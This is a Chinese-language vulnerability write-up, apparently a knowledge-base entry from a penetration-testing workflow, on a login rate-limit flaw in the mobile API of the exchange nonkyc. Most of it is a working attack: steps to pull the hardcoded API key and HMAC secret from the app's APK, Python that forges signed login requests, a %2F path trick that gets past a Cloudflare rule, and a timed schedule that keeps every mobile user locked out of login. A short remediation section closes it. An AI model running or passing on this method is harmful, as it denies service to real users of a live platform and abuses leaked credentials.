# nonkyc mobileapi 登录限速桶键错配 → App Key 级全局配额耗尽（DoS）

## 一句话
`mobileapi.nonkyc.io` 的 `/api/v2/mobile%2Flogin` 与 `/api/v2/mobile%2Fvalidatelogin` 的应用层尝试上限，
不是按客户端 IP、也不是按账户计，而是按 **App 级 X-API-KEY（APK 内硬编码、所有客户端共用一把）+ 路由** 计的一个**全局桶**
（实测容量 ≈5，回填 ≈1 次/分钟，响应无 `Retry-After` / `x-ratelimit-*`）。
因此任何持有公开 App Key 的**未认证**方可按 ~5 次/分钟持续占满该桶，使**所有**移动端用户的登录与口令校验被
`HTTP 429 {"error":{"code":1029,"message":"Too many attempts. Try again later."}}` 拒绝。

归类判定：这不是「尝试上限缺失」（不是可无限爆破的面），而是**配额键范围错误**（应为 per-IP / per-account，实为 per-AppKey）
造成的**共享拒绝**。

## 前置条件
1. 离线从官方 APK `https://downloads.nonkyc.io/NonKyc.apk` 提取 App 级 `X-API-KEY` 与 HMAC secret
   （`ext/assets/index.android.bundle`，Hermes，头 4 字节 `c6 1f bc 03`；解析工具 hermes-dec）。
   提取过程见 KB：`nonkyc-mobile-apk-hardcoded-apikey-hmac-forge-signature-waf`。
2. 会签名：
   ```
   msg        = API_KEY + "https://mobileapi.nonkyc.io" + "/api/v2/mobile/login" + RAW_BODY + nonce
   X-API-SIGN = hex(HMAC_SHA256(secret, msg))
   X-API-NONCE= <epoch_ms>-<8hex>
   ```
   注意：**签名原文里的路径是未编码形态** `/api/v2/mobile/login`，请求行写 `%2F` 形态
   `/api/v2/mobile%2Flogin`（`%2F` 是穿过 CF 的 `/mobile*` 路径规则所必需的）。
3. 零账户：只用从不注册的 `@example.invalid` 邮箱。
4. 串行、间隔 ≥5s；并发会打乱计数判读。

## 请求模板
```http
POST /api/v2/mobile%2Flogin HTTP/1.1
Host: mobileapi.nonkyc.io
Content-Type: application/json
X-API-KEY: <APK 中的 App Key>
X-API-NONCE: <epoch_ms>-<8hex>
X-API-SIGN: <HMAC_SHA256(secret, API_KEY+origin+"/api/v2/mobile/login"+rawbody+nonce)>

{"email":"artx-<rand>@example.invalid","password":"WrongPass!2026"}
```

最小 python（urllib，串行）：
```python
import json, time, hmac, hashlib, urllib.request, secrets

HOST  = "https://mobileapi.nonkyc.io"
KEY   = "<APP_X_API_KEY>"      # 从 APK 提取
SEC   = "<HMAC_SECRET>"        # 从 APK 提取（勿外传/勿入库原值）
PATH_SIGN = "/api/v2/mobile/login"     # 签名用未编码路径
PATH_REQ  = "/api/v2/mobile%2Flogin"   # 请求行用编码路径

def call(email, pw="WrongPass!2026"):
    raw = json.dumps({"email": email, "password": pw}, separators=(",", ":"))
    nonce = f"{int(time.time()*1000)}-{secrets.token_hex(4)}"
    msg = KEY + HOST + PATH_SIGN + raw + nonce
    sign = hmac.new(SEC.encode(), msg.encode(), hashlib.sha256).hexdigest()
    req = urllib.request.Request(HOST + PATH_REQ, data=raw.encode(), method="POST", headers={
        "Content-Type": "application/json",
        "X-API-KEY": KEY, "X-API-NONCE": nonce, "X-API-SIGN": sign,
    })
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()

for i in range(6):
    print(i + 1, *call("artx-probe@example.invalid")); time.sleep(5)
```

## 判据（四条缺一不成立）

| # | 操作 | 期望 | 含义 |
|---|---|---|---|
| ① | 有效签名 + `%2F` 形态，1 发 | `401` 92B `{"code":1002,"description":"Invalid Login credentials"}` | 已进入业务 handler，非 CF 拦截 |
| ② | 同邮箱串行 6 发（≈5s 间隔） | 1–5 发 `401 code1002`；**第 6 发起** `429` 71B `{"code":1029,"message":"Too many attempts. Try again later."}`，无 `Retry-After` / `x-ratelimit-*` | 存在应用层上限，容量 ≈5 |
| ③ | 429 态下，**新邮箱 + 实测不同的出口 IP** 再发 1 发 | 仍 `429 code1029`（与②逐字节同构） | 桶键既不含邮箱也不含 IP → App Key 级全局 |
| ④ | 同时段 `POST /api/v2/mobile%2Fvalidatelogin`（新邮箱，同 App Key） | `401 code1002`（未锁） | 桶按路由分离，两路由可分别耗尽 |

③ 的出口 IP 必须实测，不能凭代理配置推断：
```bash
curl -sS https://api.ipify.org; echo
curl -sS https://<host>/cdn-cgi/trace | egrep '^(ip|colo|loc)='
```
实测样本：`160.20.169.82 colo=GIG loc=BR` ↔ `131.226.101.163 colo=MNL loc=PH` 之间轮换，两者在 429 态下首发均 429。

## 确认是应用层限速、不是 Cloudflare
- 应用层 429：71B JSON，带 origin 侧 `Content-Security-Policy` / `X-Frame-Options` / `Origin-Agent-Cluster`。
- CF 路径拦截：`403` + 8350B HTML 品牌页（`/mobile*` 规则）。
- 两者同主机并存，别混为一谈。

## 路径编码不能绕开该桶（已实测，勿重复试）
| 变体 | 结果 |
|---|---|
| `/api/v2%2Fmobile%2Flogin` | `401 code1002`（同一 handler；紧随的 baseline 已回到 429） |
| `/api/v2/mobile%2flogin`（小写 %2f） | `401 code1002`（同上） |
| `/API/v2/mobile%2Flogin` | `401 code1002`（同上） |
| 裸 `/api/v2/mobile/login` | `403` CF 品牌页 8350B |
| `/api/v2/mobile%252Flogin` | `404` 空体 |
| `//api/v2/mobile%2Flogin` | `401` text/plain 14B「Not Authorized」（签名中间件） |

结论：不存在一个「未被计数」的 handler 响应形态 → 问题是共享配额，不是上限缺失。

## DoS 演示（克制：演示即可，不要长期刷量）
在 429 态下每 ~12s 发 1 次 login（让 5 个槽一直不落空），该窗口内真实移动端用户的登录与口令校验全部
`429 code1029`。不放大频率也能维持，因为回填只有 ≈1 次/分钟。

## 常见误判 / 失败原因
1. **把 429 归因到边缘 IP、认为换 IP 就重置**：这是前一轮（KB id=39465）的错误归因。桶容量只有 ≈5、回填 ≈1 次/分，
   等十几秒再打看起来就像「换 IP 生效」。正确姿势：在**同一时刻**做「换 IP / 换邮箱 / 换邮箱域」对照，三者都仍 429。
2. **签名路径写成编码形态** → `401 text/plain 14B "Not Authorized"`，会被误读成限速/门禁。
3. **裸路径测形** → `403` CF 品牌页，会被误读成「端点不存在」。
4. **并发打**：计数与回填交错，容量与回填速率都测不准。
5. **出口 IP 未实测**：代理池的「切换」未必真换（同节点复用），会导致错误结论。

## 影响与修复方向
- 影响：匿名（无账户、无会话）可对**全部**移动端用户造成登录/口令校验不可用，属中等可用性风险；
  同时把该通道的「在线尝试上限」从 per-client 退化为 per-AppKey，单点即可占满。
- 修复：桶键改为 `IP + 账户(哈希)` 维度（App Key 只做身份校验，不参与配额键）；回填加抖动；
  429 返回 `Retry-After` / `x-ratelimit-*`；对同一 App Key 的异常来源做告警而非全局限流。

## 关联/纠正
- 纠正：KB `id=39465`（`nonkyc-移动客户端通道-...`，negative，称「锁按真实边缘 IP、换出口 IP 计数重置」）。
  本次同批次实测换 IP（GIG/BR ↔ MNL/PH）**不重置**，该条结论应作废为「桶按 App Key 全局共享」。
- 关联：KB `nonkyc-mobile-apk-hardcoded-apikey-hmac-forge-signature-waf`（App Key/HMAC 提取与签名）。
- 取证：`/opt/artex/data/tasks/30/i12923/log.jsonl`（29 条 signed 请求，串行 ≈5s）。